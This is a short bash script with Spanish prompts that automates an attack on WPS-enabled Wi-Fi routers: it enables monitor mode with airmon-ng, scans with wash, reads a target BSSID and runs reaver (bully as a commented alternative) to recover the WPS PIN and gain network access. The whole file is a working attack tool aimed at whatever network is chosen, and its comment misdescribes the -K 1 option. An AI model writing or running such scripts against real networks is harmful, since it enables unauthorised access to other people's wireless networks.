#!/bin/bash

# wps_attack.sh

if [ "$EUID" -ne 0 ]; then 
    echo "Ejecutar como root"
    exit 1
fi

INTERFACE="wlan0mon"

echo "[*] Iniciando modo monitor..."
airmon-ng start wlan0

echo "[*] Escaneando redes con WPS habilitado..."
wash -i $INTERFACE

echo "[*] Introduce el BSSID objetivo:"
read TARGET_BSSID

echo "[*] Iniciando ataque WPS con Reaver..."
# -vv = verbose, -K 1 = usar PIN vacío si es vulnerable
reaver -i $INTERFACE -b $TARGET_BSSID -vv -K 1 -c 6

# Alternativa con Bully (más rápido)
# bully -b $TARGET_BSSID -c 6 -i $INTERFACE -v 3